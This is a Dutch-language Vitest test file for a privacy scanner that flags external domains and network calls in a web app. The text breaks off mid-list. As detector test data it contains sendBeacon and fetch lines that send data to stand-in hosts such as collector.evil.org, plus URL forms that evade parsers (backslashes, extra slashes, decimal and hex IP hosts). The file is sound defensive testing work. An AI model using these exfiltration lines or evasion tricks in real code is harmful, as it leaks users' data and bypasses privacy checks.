// @vitest-environment node
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import {
  ConfigFout,
  formatteer,
  NETWERK_UITZONDERINGEN,
  isBronPad,
  isNetwerkPad,
  isToegestaan,
  laadAllowlist,
  run,
  scanBestanden,
  scanBronnen,
  scanNetwerkBronnen,
  scanNetwerkcode,
  valideerAllowlist,
  vindHosts,
  vindNetwerkcode,
} from './privacy-guard.mjs'

// Bewaakt ADR-0001 en architectuur §8.6 (#6): elk extern domein buiten de allowlist doet de
// check falen. Vervangt de vroegere lettertypetest (#3): die gevallen staan hieronder.

const ALLOWLIST = valideerAllowlist({
  domeinen: [
    { domein: 'www.w3.org', soort: 'tekst', reden: 'XML-namespace' },
    { domein: 'react.dev', soort: 'tekst', reden: 'Tekst van foutmeldingen' },
    { domein: 'graph.microsoft.com', soort: 'verbinding', reden: 'ADR-0002' },
  ],
})

function overtredingen(pad, inhoud) {
  return scanBestanden([{ pad, inhoud }], ALLOWLIST)
}

describe('privacy-guard: moet falen', () => {
  it.each([
    ['fetch naar example.com in .ts', 'src/a.ts', "fetch('https://example.com')", 'example.com'],
    ['WebSocket', 'src/a.ts', "new WebSocket('wss://evil.example.net')", 'evil.example.net'],
    ['ws zonder tls', 'src/a.ts', "new WebSocket('ws://evil.org/s')", 'evil.org'],
    ['ftp', 'src/a.ts', "const x = 'ftp://files.evil.org/a'", 'files.evil.org'],
    ['localhost (resolvet naar de eigen pc)', 'src/a.ts', "fetch('http://localhost:9999/c')", 'localhost'],
    ['subdomein van localhost', 'src/a.ts', "'http://app.localhost:5173/'", 'app.localhost'],
    [
      'CSS @import url() naar Google Fonts',
      'src/a.css',
      "@import url('https://fonts.googleapis.com/css2?family=X');",
      'fonts.googleapis.com',
    ],
    ['CSS @import met string naar Typekit', 'src/a.css', '@import "https://use.typekit.net/abc.css";', 'use.typekit.net'],
    ['CSS protocol-relatief in url()', 'src/a.css', 'src: url(//fonts.gstatic.com/x.woff2);', 'fonts.gstatic.com'],
    ['CSS protocol-relatief in @import', 'src/a.css', "@import '//fonts.gstatic.com/x.css';", 'fonts.gstatic.com'],
    ['Bunny Fonts', 'src/a.css', 'src: url(https://fonts.bunny.net/inter/x.woff2);', 'fonts.bunny.net'],
    ['jsDelivr', 'src/a.ts', "import('https://cdn.jsdelivr.net/npm/x')", 'cdn.jsdelivr.net'],
    ['unpkg', 'index.html', '<script src="https://unpkg.com/x"></script>', 'unpkg.com'],
    ['SVG image href', 'public/p.svg', '<svg><image href="https://tracker.net/p.png"/></svg>', 'tracker.net'],
    ['SVG xlink:href protocol-relatief', 'public/p.svg', '<svg><image xlink:href="//tracker.net/p.png"/></svg>', 'tracker.net'],
    ['HTML script protocol-relatief', 'index.html', '<script src="//cdn.example.org/x.js"></script>', 'cdn.example.org'],
    ['srcset absoluut', 'index.html', '<img srcset="a.png 1x, https://cdn.evil.org/b.png 2x">', 'cdn.evil.org'],
    ['srcset protocol-relatief als tweede kandidaat', 'index.html', '<img srcset="a.png 1x, //cdn.evil.org/b.png 2x">', 'cdn.evil.org'],
    ['form action', 'index.html', '<form action="//collect.evil.org/f">', 'collect.evil.org'],
    ['video poster', 'index.html', "<video poster='//img.evil.org/p.jpg'>", 'img.evil.org'],
    ['hoofdletters', 'src/a.ts', "fetch('HTTPS://Fonts.GoogleAPIs.com/x')", 'fonts.googleapis.com'],
    ['host met poort', 'src/a.ts', "fetch('https://evil.org:8443/')", 'evil.org'],
    ['host met credentials', 'src/a.ts', "fetch('https://user:pw@evil.org/')", 'evil.org'],
    ['host met slotpunt', 'src/a.ts', "fetch('https://evil.org./')", 'evil.org'],
    ['IPv4-adres', 'src/a.ts', "fetch('http://192.0.2.1/')", '192.0.2.1'],
    ['IPv6-adres', 'src/a.ts', "fetch('http://[2001:db8::1]:80/')", '[2001:db8::1]'],
    ['subdomein van w3.org', 'src/a.ts', "fetch('https://x.www.w3.org/')", 'x.www.w3.org'],
    ['subdomein van react.dev', 'src/a.ts', "fetch('https://evil.react.dev/')", 'evil.react.dev'],
    ['react.dev als suffix', 'src/a.ts', "fetch('https://notreact.dev/')", 'notreact.dev'],
    ['example.com', 'src/a.ts', "'https://example.com/x'", 'example.com'],
    ['JSON-geëscapete URL', 'dist/a.json', '{"u":"https:\\/\\/evil.org\\/x"}', 'evil.org'],
    ['data-src (lazy loading)', 'index.html', '<img data-src="//cdn.evil.org/x.png">', 'cdn.evil.org'],
    ['DSL-syntax met vierkante haak', 'src/a.ts', '[qr: https://evil.org]', 'evil.org'],
    ['JSX-attribuut', 'src/a.tsx', "<img src={'//cdn.evil.org/x.png'} />", 'cdn.evil.org'],
    // Protocol-relatief in JS-aanroepen: op een https-pagina wordt dat https://host.
    ['fetch protocol-relatief', 'src/a.ts', 'fetch("//evil.org/x")', 'evil.org'],
    ['dynamische import protocol-relatief', 'src/a.ts', 'import("//evil.org/a.js")', 'evil.org'],
    ['sendBeacon protocol-relatief', 'src/a.ts', "navigator.sendBeacon('//collector.evil.org/c', d)", 'collector.evil.org'],
    ['sendBeacon zonder pad', 'src/a.ts', 'navigator.sendBeacon("//evil.org")', 'evil.org'],
    ['new URL protocol-relatief', 'src/a.ts', "new URL('//evil.org', location)", 'evil.org'],
    ['XHR protocol-relatief', 'src/a.ts', "xhr.open('POST','//evil.org')", 'evil.org'],
    ['WebSocket protocol-relatief', 'src/a.ts', 'new WebSocket(`//ws.evil.org/s`)', 'ws.evil.org'],
    ['spatie na het aanhalingsteken', 'src/a.ts', "fetch(' //evil.org/x')", 'evil.org'],
    ['geminificeerd in dist', 'dist/assets/i.js', 'n.sendBeacon("//collector.evil.org/c",JSON.stringify(e))', 'collector.evil.org'],
    ['JSON-geëscapet protocol-relatief', 'dist/a.json', '{"u":"\\/\\/evil.org\\/x"}', 'evil.org'],
    ['protocol-relatief IPv4', 'src/a.ts', "fetch('//192.0.2.1/x')", '192.0.2.1'],
    ['protocol-relatief IPv6', 'src/a.ts', "fetch('//[2001:db8::1]/x')", '[2001:db8::1]'],
    ['protocol-relatief in HTML-inline script', 'index.html', "<script>fetch('//evil.org')</script>", 'evil.org'],
    // WHATWG-URL-parser: bij een speciaal schema (http, https, ws, wss, ftp) gelden `\` en `/`
    // allebei als scheidingsteken en worden extra slashes genegeerd. Allemaal https://evil.org.
    ['drie slashes', 'src/a.ts', "fetch('///evil.org/x')", 'evil.org'],
    ['sendBeacon met drie slashes', 'src/a.ts', "navigator.sendBeacon('///collector.evil.org/c', d)", 'collector.evil.org'],
    ['dubbele backslash (runtime \\\\evil.org)', 'src/a.ts', String.raw`fetch('\\\\evil.org/x')`, 'evil.org'],
    ['slash en backslash', 'src/a.ts', String.raw`fetch('/\\evil.org/x', {method: 'POST', body})`, 'evil.org'],
    ['backslash en slash', 'src/a.ts', String.raw`fetch('\\/evil.org/x')`, 'evil.org'],
    ['letterlijke backslashes in HTML', 'index.html', String.raw`<img src="\\evil.org/p.png">`, 'evil.org'],
    ['slash-backslash in een HTML-attribuut zonder aanhalingstekens', 'index.html', String.raw`<img src=/\evil.org/p.png>`, 'evil.org'],
    ['drie slashes in CSS url()', 'src/a.css', 'src: url(///fonts.evil.org/x.woff2);', 'fonts.evil.org'],
    ['backslash in srcset', 'index.html', String.raw`<img srcset="a.png 1x, /\cdn.evil.org/b.png 2x">`, 'cdn.evil.org'],
    ['absoluut met drie slashes', 'src/a.ts', "fetch('https:///evil.org/x')", 'evil.org'],
    ['absoluut met backslashes', 'src/a.ts', String.raw`fetch('https:\\\\evil.org/x')`, 'evil.org'],
    ['absoluut met slash en backslash', 'src/a.ts', String.raw`fetch('https:/\\evil.org/x')`, 'evil.org'],
    ['JSON-geëscapet met drie slashes', 'dist/a.json', String.raw`{"u":"\/\/\/evil.org\/x"}`, 'evil.org'],
    // Een ander schema dan de pagina (https) heeft geen slashes nodig: `wss:evil.org` is
    // wss://evil.org, en `http:evil.org` wordt voor een afbeelding https://evil.org.
    ['ander schema zonder slashes', 'src/a.ts', "new WebSocket('wss:evil.org/s')", 'evil.org'],
    ['ander schema met één slash', 'src/a.ts', "img.src = 'http:/evil.org/p.png'", 'evil.org'],
    // Een host die op een getal eindigt, is voor de browser een IPv4-adres (decimaal, hex, octaal).
    ['decimaal IPv4-adres', 'src/a.ts', "fetch('//1572395042/x')", '1572395042'],
    ['hexadecimaal IPv4-adres', 'src/a.ts', "fetch('//0x5db8d822/x')", '0x5db8d822'],
    ['octaal IPv4-adres', 'src/a.ts', "fetch('//0135.0270.0330.042/x')", '0135.0270.0330.042'],
    ['decimaal IPv4-adres met drie slashes', 'src/a.ts', "navigator.sendBeacon('///1572395042', d)", '1572395042'],
    ['decimaal IPv4-adres absoluut', 'src/a.ts', "fetch('https://1572395042/')", '1572395042'],
  ])('%s', (_naam, pad, inhoud, host) => {
    const gevonden = overtredingen(pad, inhoud)
    expect(gevonden.map((o) => o.host)).toEqual([host])
  })

  it('vindt meerdere treffers en geeft het juiste regelnummer', () => {
    const gevonden = overtredingen('src/a.ts', "// ok\nfetch('https://a.evil.org')\n\nfetch('https://b.evil.org')")
    expect(gevonden.map((o) => [o.regel, o.host])).toEqual([
      [2, 'a.evil.org'],
      [4, 'b.evil.org'],
    ])
  })

  it('markeert een host die geen geldige hostnaam is, zonder de ruwe tekst te tonen', () => {
    // Een URL die in runtime wordt opgebouwd, kunnen we niet controleren: liever falen dan
    // stil doorlaten.
    const gevonden = overtredingen('src/a.ts', 'fetch(`https://${host}/x`)')
    expect(gevonden).toHaveLength(1)
    expect(gevonden[0].host).toBe('(ongeldige host)')
  })

  it('markeert een runtime-host na geëscapete backslashes (runtime \\\\host)', () => {
    const gevonden = overtredingen('src/a.ts', String.raw`fetch(` + '`\\\\\\\\${host}/x`)')
    expect(gevonden.map((o) => o.host)).toEqual(['(ongeldige host)'])
  })

  it('markeert een protocol-relatieve template-URL met runtime-host', () => {
    const gevonden = overtredingen('src/a.ts', 'fetch(`//${host}/x`)')
    expect(gevonden.map((o) => o.host)).toEqual(['(ongeldige host)'])
  })

  it('markeert een niet-ASCII-hostnaam (IDN-homoniemen)', () => {
    const gevonden = overtredingen('src/a.ts', "fetch('https://exämple.org/')")
    expect(gevonden.map((o) => o.host)).toEqual(['(ongeldige host)'])
  })
})

describe('privacy-guard: moet slagen', () => {
  it.each([
    ['SVG-namespace', 'public/a.svg', '<svg xmlns="http://www.w3.org/2000/svg"></svg>'],
    ['gereserveerd .example', 'src/a.ts', "qr('https://voorbeeld.example/contact')"],
    ['DSL-syntax met vierkante haak', 'src/a.ts', '[qr: https://voorbeeld.example]'],
    ['gereserveerd .test', 'src/a.ts', "'https://app.test/'"],
    ['gereserveerd .invalid', 'src/a.ts', "'https://x.invalid/'"],
    ['data-URL', 'src/a.css', 'background: url(data:image/png;base64,iVBORw0KGgo=);'],
    ['blob-URL', 'src/a.ts', "img.src = 'blob:'"],
    ['mailto', 'src/a.ts', "'mailto:a@b.be'"],
    ['relatieve url()', 'src/a.css', 'background: url(./x.svg);'],
    ['absoluut pad', 'index.html', '<link rel="icon" href="/vite.svg" />'],
    ['domein uit de allowlist', 'src/a.ts', "fetch('https://graph.microsoft.com/v1.0/me')"],
    ['JS-commentaar is geen protocol-relatieve URL', 'src/a.ts', '// fonts.example.org is niet meer nodig'],
    ['URL-schema zonder host (opbouw van een prefix)', 'src/a.ts', "s.startsWith('https://')"],
    ['beletselteken in commentaar', 'src/a.ts', '// een <img src="https://..."> mag niet'],
    ['string met alleen //', 'src/a.ts', "const p = '//' + pad"],
    ['commentaar in een string', 'src/a.ts', "const s = '// niet meer nodig'"],
    ['sourceMappingURL in een string', 'dist/a.js', 'e+"//# sourceMappingURL="+u'],
    ['protocol-relatief naar gereserveerd domein', 'src/a.ts', "fetch('//api.voorbeeld.example/x')"],
    ['protocol-relatief naar de allowlist', 'src/a.ts', "fetch('//graph.microsoft.com/v1.0/me')"],
    ['enkel label na // (geen extern domein)', 'src/a.ts', "const s = '//foo'"],
    ['enkel label na /// (geen extern domein)', 'src/a.ts', "const s = '///foo'"],
    ['drie slashes in commentaar in een string', 'src/a.ts', "const s = '/// <reference />'"],
    ['Windows-pad met backslashes', 'src/a.ts', String.raw`const p = '\\\\server\\share'`],
    ['regex met backslashes', 'src/a.ts', String.raw`const re = /\\\\n/`],
    ['escape-helper in geminificeerde code', 'dist/a.js', 'e.replace(/[.*+?^${}()|[\\]\\\\]/g,"\\\\$&")'],
    ['escape-template in geminificeerde code', 'dist/a.js', String.raw`e.replace(Ej,t=>` + '`\\\\${t}`)'],
    ['CSS-escape in geminificeerde code', 'dist/a.js', String.raw`e.slice(0,-1)+"\\"+e.charCodeAt(0)`],
    ['getal na // in commentaar-string', 'src/a.ts', "const s = '// 2024'"],
    ['https: als protocolwaarde', 'src/a.ts', "location.protocol === 'https:'"],
    ['objectsleutel http in geminificeerde code', 'dist/a.js', '{http:e,https:t,ws:n}'],
    ['woord dat op ws eindigt', 'src/a.ts', 'const o = {rows:e.length, news:a.b}'],
    ['hetzelfde schema met één slash is een pad', 'src/a.ts', "'https:/pad'"],
  ])('%s', (_naam, pad, inhoud) => {
    expect(overtredingen(pad, inhoud)).toEqual([])
  })
})

describe('isBronPad', () => {
  it.each([
    ['apps/gezinsplan/vite.config.ts', false],
    ['vitest.config.ts', false],
    ['packages/core/vitest.config.ts', false],
    ['apps/gezinsplan/src/test/setup.ts', false],
    ['apps/gezinsplan/e2e/csp.spec.ts', false],
    ['apps/gezinsplan/src/App.test.tsx', false],
    ['docs/architectuur.md', false],
    ['docs/seats.html', true],
    // Dieper dan het root-niveau van een workspace telt de uitzondering niet.
    ['apps/gezinsplan/src/vite.config.ts', true],
    ['packages/core/src/lib/vite.config.ts', true],
    ['packages/core/src/x/src/test/a.ts', true],
    ['apps/gezinsplan/src/App.tsx', true],
  ])('%s → %s', (pad, verwacht) => {
    expect(isBronPad(pad)).toBe(verwacht)
  })
})

describe('minified code zonder slashes (vals alarm DOMPurify)', () => {
  it('?ws:x.PARSER_MEDIA_TYPE is geen URL', () => {
    expect(vindHosts('ti=go.indexOf(x.PARSER_MEDIA_TYPE)===-1?ws:x.PARSER_MEDIA_TYPE', 'dist/a.js')).toEqual([])
  })
  it('een RegExp-bron als "\\\\p{L}" is geen URL', () => {
    expect(vindHosts('const Yc=new RegExp("\\\\p{L}","u")', 'dist/a.js')).toEqual([])
  })
  it('minified objectsleutel WS:$y is geen URL', () => {
    expect(vindHosts('TLD:Qy,WORD:eo,WS:$y});', 'dist/a.js')).toEqual([])
  })
  it('wss:evil.org wordt nog altijd gemeld', () => {
    expect(vindHosts("new WebSocket('wss:evil.org/s')", 'dist/a.js').map((t) => t.host)).toContain('evil.org')
  })
})

describe('vindHosts', () => {
  it('normaliseert naar kleine letters, zonder poort en slotpunt', () => {
    expect(vindHosts('x HTTPS://WWW.W3.ORG.:443/x').map((t) => t.host)).toEqual(['www.w3.org'])
  })
})

describe('isToegestaan', () => {
  it('telt alleen exacte overeenkomst', () => {
    expect(isToegestaan('www.w3.org', ALLOWLIST)).toBe(true)
    expect(isToegestaan('w3.org', ALLOWLIST)).toBe(false)
    expect(isToegestaan('x.www.w3.org', ALLOWLIST)).toBe(false)
  })

  it('laat example.com, .org en .net bewust niet toe', () => {
    for (const host of ['example.com', 'example.org', 'example.net']) {
      expect(isToegestaan(host, ALLOWLIST)).toBe(false)
    }
  })

  it('laat een TLD die op een gereserveerde lijkt niet toe', () => {
    expect(isToegestaan('evil.examples', ALLOWLIST)).toBe(false)
    expect(isToegestaan('evilexample', ALLOWLIST)).toBe(false)
  })
})

describe('allowlist valideren', () => {
  const geldig = { domein: 'xeweb.be', soort: 'tekst', reden: 'Link naar de uitgever' }

  it.each([
    ['geen object', null],
    ['geen lijst domeinen', {}],
    ['entry zonder reden', { domeinen: [{ domein: 'xeweb.be', soort: 'tekst' }] }],
    ['lege reden', { domeinen: [{ ...geldig, reden: '   ' }] }],
    ['onbekende soort', { domeinen: [{ ...geldig, soort: 'cdn' }] }],
    ['wildcard', { domeinen: [{ ...geldig, domein: '*.xeweb.be' }] }],
    ['hoofdletters', { domeinen: [{ ...geldig, domein: 'XeWeb.be' }] }],
    ['URL in plaats van domein', { domeinen: [{ ...geldig, domein: 'https://xeweb.be' }] }],
    ['IP-adres', { domeinen: [{ ...geldig, domein: '192.0.2.1' }] }],
    ['dubbel domein', { domeinen: [geldig, geldig] }],
    ['onbekend veld', { domeinen: [{ ...geldig, extra: 1 }] }],
  ])('weigert: %s', (_naam, json) => {
    expect(() => valideerAllowlist(json)).toThrow(ConfigFout)
  })

  it('aanvaardt de echte allowlist van de repo', () => {
    expect(() => laadAllowlist()).not.toThrow()
  })
})

describe('run: exitcodes en uitvoer', () => {
  const mappen = []
  afterEach(() => {
    for (const m of mappen.splice(0)) rmSync(m, { recursive: true, force: true })
  })

  function tijdelijkeRepo(allowlist, bestanden = {}) {
    const root = mkdtempSync(join(tmpdir(), 'guard-'))
    mappen.push(root)
    const allowlistPad = join(root, 'allowlist.json')
    writeFileSync(allowlistPad, typeof allowlist === 'string' ? allowlist : JSON.stringify(allowlist))
    for (const [pad, inhoud] of Object.entries(bestanden)) {
      mkdirSync(join(root, pad, '..'), { recursive: true })
      writeFileSync(join(root, pad), inhoud)
    }
    return { root, allowlistPad }
  }

  function draai(opties) {
    const uit = []
    const fout = []
    const code = run({ ...opties, log: (s) => uit.push(s), fout: (s) => fout.push(s) })
    return { code, uit: uit.join('\n'), fout: fout.join('\n') }
  }

  it('geeft 2 bij een allowlist-entry zonder reden', () => {
    const repo = tijdelijkeRepo({ domeinen: [{ domein: 'xeweb.be', soort: 'tekst' }] }, { 'dist/a.js': 'x' })
    expect(draai({ ...repo, modus: 'dist' }).code).toBe(2)
  })

  it('geeft 2 bij een onleesbare allowlist', () => {
    const repo = tijdelijkeRepo('{ geen json', { 'dist/a.js': 'x' })
    expect(draai({ ...repo, modus: 'dist' }).code).toBe(2)
  })

  it('geeft 2 als er nul bestanden gescand worden', () => {
    const repo = tijdelijkeRepo({ domeinen: [] })
    mkdirSync(join(repo.root, 'dist'))
    expect(draai({ ...repo, modus: 'dist' }).code).toBe(2)
  })

  it('geeft 2 als dist niet bestaat', () => {
    const repo = tijdelijkeRepo({ domeinen: [] })
    expect(draai({ ...repo, modus: 'dist' }).code).toBe(2)
  })

  it('geeft 0 zonder overtredingen en 1 met overtredingen', () => {
    const goed = tijdelijkeRepo({ domeinen: [] }, { 'dist/a.js': "x='https://voorbeeld.example'" })
    expect(draai({ ...goed, modus: 'dist' }).code).toBe(0)
    const fout = tijdelijkeRepo({ domeinen: [] }, { 'dist/a.js': "fetch('https://example.com')" })
    expect(draai({ ...fout, modus: 'dist' }).code).toBe(1)
  })

  // #106: de shell bouwt tot #108 naar apps/shell/dist; de guard moet ook die build zien.
  it('faalt op een extern domein in apps/shell/dist', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/a.js': 'x', 'apps/shell/package.json': '{}', 'apps/shell/dist/assets/i.js': "fetch('https://evil.org/c')" },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(1)
    expect(r.fout).toMatch(/^apps\/shell\/dist\/assets\/i\.js:1\s+evil\.org$/m)
  })

  it('geeft 2 als apps/shell bestaat maar apps/shell/dist niet (vergeten build)', () => {
    const repo = tijdelijkeRepo({ domeinen: [] }, { 'dist/a.js': 'x', 'apps/shell/package.json': '{}' })
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(2)
    expect(r.fout).toContain('apps/shell/dist/')
  })

  it('telt een schone apps/shell/dist mee in de gescande bestanden', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/a.js': 'x', 'apps/shell/package.json': '{}', 'apps/shell/dist/index.html': '<p>x</p>' },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(0)
    expect(r.uit).toContain('2 bestanden')
  })

  // #179: Signaleringsplan bouwt naar dist/signaleringsplan/ (het pad op app.binnenzak.be). De scan
  // van dist/ dekt die map vanzelf; een vergeten of gewiste build mag geen stille groene guard geven.
  it('faalt op een extern domein in dist/signaleringsplan', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/a.js': 'x', 'apps/signaleringsplan/package.json': '{}', 'dist/signaleringsplan/assets/i.js': "fetch('https://evil.org/c')" },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(1)
    expect(r.fout).toMatch(/^dist\/signaleringsplan\/assets\/i\.js:1\s+evil\.org$/m)
  })

  it('geeft 2 als apps/signaleringsplan bestaat maar dist/signaleringsplan niet (vergeten of gewiste build)', () => {
    const repo = tijdelijkeRepo({ domeinen: [] }, { 'dist/a.js': 'x', 'apps/signaleringsplan/package.json': '{}' })
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(2)
    expect(r.fout).toContain('dist/signaleringsplan/')
  })

  it('vraagt geen apps/signaleringsplan/dist meer: dist/signaleringsplan volstaat', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/a.js': 'x', 'apps/signaleringsplan/package.json': '{}', 'dist/signaleringsplan/index.html': '<p>x</p>' },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(0)
    expect(r.uit).toContain('2 bestanden')
  })

  it('scant ook tekstbestanden met een andere extensie in dist, maar slaat binaire over', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/robots.txt': 'Sitemap: https://evil.org/s.xml', 'dist/x.png': Buffer.from([0x89, 0, 0x68, 0x74]) },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(1)
    expect(r.fout).toMatch(/^dist\/robots\.txt:1\s+evil\.org$/m)
  })

  it('toont pad:regel en host, nooit de rest van de regel', () => {
    const repo = tijdelijkeRepo(
      { domeinen: [] },
      { 'dist/a.js': "ok\nconst naam = 'Jolien Verhaegen'; fetch('https://evil.org/?n=' + naam)" },
    )
    const r = draai({ ...repo, modus: 'dist' })
    expect(r.code).toBe(1)
    const alles = r.uit + '\n' + r.fout
    expect(alles).toMatch(/dist\/a\.js:2\s+evil\.org/)
    expect(alles).not.toContain('Jolien')
    expect(alles).not.toContain('fetch')
    expect(alles).not.toContain('?n=')
  })
})

describe('formatteer', () => {
  it('geeft één regel per overtreding', () => {
    expect(formatteer([{ pad: 'src/a.ts', regel: 3, host: 'evil.org' }])).toEqual(['src/a.ts:3  evil.org'])
  })
})

describe('integratie: de echte repo', () => {
  // Vervangt src/geenExterneLettertypes.test.ts: de broncode van deze repo bevat geen enkel
  // extern domein buiten de allowlist, ook geen lettertype-CDN.
  it('scanBronnen vindt bestanden en nul overtredingen', () => {
    const { bestanden, overtredingen } = scanBronnen()
    expect(bestanden.length).toBeGreaterThan(20)
    expect(bestanden).toContain('apps/gezinsplan/index.html')
    expect(bestanden).toContain('docs/seats.html')
    expect(bestanden).toContain('apps/gezinsplan/public/favicon.svg')
    expect(bestanden).toContain('apps/gezinsplan/src/app.css')
    // #106: de bronscan dekt de shell (via git ls-files apps), maar niet haar config of e2e.
    expect(bestanden).toContain('apps/shell/index.html')
    expect(bestanden).toContain('apps/shell/src/App.tsx')
    expect(bestanden).toContain('apps/shell/src/RecentList.tsx')
    expect(bestanden).not.toContain('apps/shell/vite.config.ts')
    expect(bestanden.some((p) => p.startsWith('apps/shell/e2e/'))).toBe(false)
    expect(bestanden.some((p) => /\.test\./.test(p))).toBe(false)
    expect(overtredingen).toEqual([])
  })
})

describe('netwerkcode in de gedeelde packages (#172, ADR-0001)', () => {
  const wat = (tekst, pad) => vindNetwerkcode(tekst, pad).map((t) => t.wat)

  it.each([
    ['fetch', "export const f = () => fetch('/api')", 'fetch'],
    ['window.fetch', 'export const f = () => window.fetch(x)', 'fetch'],
    ['globalThis[\'fetch\']', "export const f = () => globalThis['fetch'](x)", 'fetch'],
    ['XMLHttpRequest', 'const x = new XMLHttpRequest()', 'XMLHttpRequest'],
    ['WebSocket', 'const w = new WebSocket(u)', 'WebSocket'],
    ['EventSource', 'const e = new EventSource(u)', 'EventSource'],
    ['sendBeacon', 'navigator.sendBeacon(u, b)', 'sendBeacon'],
    ['import() van een URL', "await import('https://evil.org/x.js')", 'import() van een URL'],
    ['import() protocol-relatief', "await import('//evil.org/x.js')", 'import() van een URL'],
    ['import() met een data-URL', "await import('data:text/javascript,1')", 'import() van een URL'],
    ['import() met een variabele', 'await import(pad)', 'import() zonder vaste module'],
    ['import() met een template', 'await import(`./${pad}`)', 'import() zonder vaste module'],
  ])('vindt %s', (_naam, tekst, verwacht) => {
    expect(wat(tekst, 'packages/core/src/a.ts')).toContain(verwacht)
  })

  it('vindt het ook in TSX, met het juiste regelnummer', () => {
    const treffers = vindNetwerkcode('export function A() {\n  return <button onClick={() => fetch(u)} />\n}\n', 'packages/ui/src/A.tsx')
    expect(treffers).toEqual([{ regel: 2, wat: 'fetch' }])
  })

  it.each([
    ['commentaar', "// niet via fetch('/config.json')\n/* XMLHttpRequest, WebSocket */\nexport const a = 1"],
    ['een string', "export const tekst = 'geen fetch of sendBeacon hier'"],
    ['een gewone import()', "export const m = () => import('./lokaal')"],
    ['een gelijkende naam', 'export const prefetch = 1; const fetched = 2; export { fetched }'],
  ])('geen vals alarm bij %s', (_naam, tekst) => {
    expect(vindNetwerkcode(tekst, 'packages/core/src/a.ts')).toEqual([])
  })

  it('scanNetwerkcode geeft pad, regel en wat, nooit de regel zelf', () => {
    expect(scanNetwerkcode([{ pad: 'packages/core/src/a.ts', inhoud: "const geheim = 'x'\nfetch(geheim)" }])).toEqual([
      { pad: 'packages/core/src/a.ts', regel: 2, wat: 'fetch' },
    ])
  })

  it('isNetwerkPad: de packages core, connectors, ui en export, zonder tests, testkit en contractsuite', () => {
    expect(isNetwerkPad('packages/core/src/recent.ts')).toBe(true)
    expect(isNetwerkPad('packages/connectors/src/encrypted.ts')).toBe(true)
    expect(isNetwerkPad('packages/ui/src/UnlockScreenView.tsx')).toBe(true)
    expect(isNetwerkPad('packages/export/src/index.ts')).toBe(true)
    expect(isNetwerkPad('packages/core/src/recent.test.ts')).toBe(false)
    expect(isNetwerkPad('packages/core/src/testkit.ts')).toBe(false)
    expect(isNetwerkPad('packages/connectors/src/contract.ts')).toBe(false)
    expect(isNetwerkPad('packages/ui/src/styles.css')).toBe(false)
    // De licentie haalt bewust een token op (ADR-0005); die valt hier niet onder.
    expect(isNetwerkPad('packages/license/src/fetch.ts')).toBe(false)
    expect(isNetwerkPad('apps/gezinsplan/src/App.tsx')).toBe(false)
  })

  // #177: de app Signaleringsplan heeft geen eigen netwerkcode; alle opslag loopt via de packages.
  it('isNetwerkPad: ook de bron van Signaleringsplan, zonder tests en zonder config', () => {
    expect(isNetwerkPad('apps/signaleringsplan/src/App.tsx')).toBe(true)
    expect(isNetwerkPad('apps/signaleringsplan/src/usePlan.ts')).toBe(true)
    expect(isNetwerkPad('apps/signaleringsplan/src/usePlan.test.tsx')).toBe(false)
    expect(isNetwerkPad('apps/signaleringsplan/vite.config.ts')).toBe(false)
  })

  it('een fetch in apps/signaleringsplan/src/ wordt gevonden', () => {
    const root = mkdtempSync(join(tmpdir(), 'guard-netwerk-'))
    try {
      mkdirSync(join(root, 'apps/signaleringsplan/src'), { recursive: true })
      writeFileSync(join(root, 'apps/signaleringsplan/src/lek.ts'), "export const lek = (plan: string) => fetch('/x', { method: 'POST', body: plan })\n")
      writeFileSync(join(root, 'apps/signaleringsplan/src/Lek.tsx'), 'export const Lek = ({ u }: { u: string }) => <img src={u} />\n')
      const { bestanden, overtredingen } = scanNetwerkBronnen(root, ['apps/signaleringsplan/src/lek.ts', 'apps/signaleringsplan/src/Lek.tsx'])
      expect(bestanden).toEqual(['apps/signaleringsplan/src/lek.ts', 'apps/signaleringsplan/src/Lek.tsx'])
      expect(overtredingen).toEqual([
        { pad: 'apps/signaleringsplan/src/lek.ts', regel: 1, wat: 'fetch' },
        { pad: 'apps/signaleringsplan/src/Lek.tsx', regel: 1, wat: 'dynamische src' },
      ])
    } finally {
      rmSync(root, { recursive: true, force: true })
    }
  })

  // Aangepast na de review van #172: de brede regex voor elk bestand met de naam testkit.ts of
  // contract.ts is vervangen door deze twee exacte paden, elk met een reden. Netwerkcode in
  // productiecode krijgt nog altijd geen uitzondering.
  it('alleen de testkit en de contractsuite zijn uitgezonderd, op hun exacte pad en met een reden', () => {
    expect([...NETWERK_UITZONDERINGEN.keys()].sort()).toEqual(['packages/connectors/src/contract.ts', 'packages/core/src/testkit.ts'])
    for (const reden of NETWERK_UITZONDERINGEN.values()) expect(reden).toMatch(/\S{10,}/)
  })

  it('een bestand met dezelfde naam op een ander pad valt wel onder de check', () => {
    expect(isNetwerkPad('packages/ui/src/sessie/contract.ts')).toBe(true)
    expect(isNetwerkPad('packages/connectors/src/m365/testkit.ts')).toBe(true)
    expect(isNetwerkPad('packages/core/src/contract.ts')).toBe(true)
    expect(isNetwerkPad('packages/connectors/src/testkit.ts')).toBe(true)
  })

  it.each([
    ['new Image()', "const i = new Image(); i.src = u + '?d=' + titel", 'new Image()'],
    ['new window.Image()', 'const i = new window.Image()', 'new Image()'],
    ['WebTransport', 'const w = new WebTransport(u)', 'WebTransport'],
    ['RTCPeerConnection', 'const p = new RTCPeerConnection(c)', 'RTCPeerConnection'],
    ['Worker', "const w = new Worker('/w.js')", 'Worker'],
    ['SharedWorker', "const w = new SharedWorker('/w.js')", 'SharedWorker'],
    ['importScripts', "importScripts('https://evil.org/x.js')", 'importScripts'],
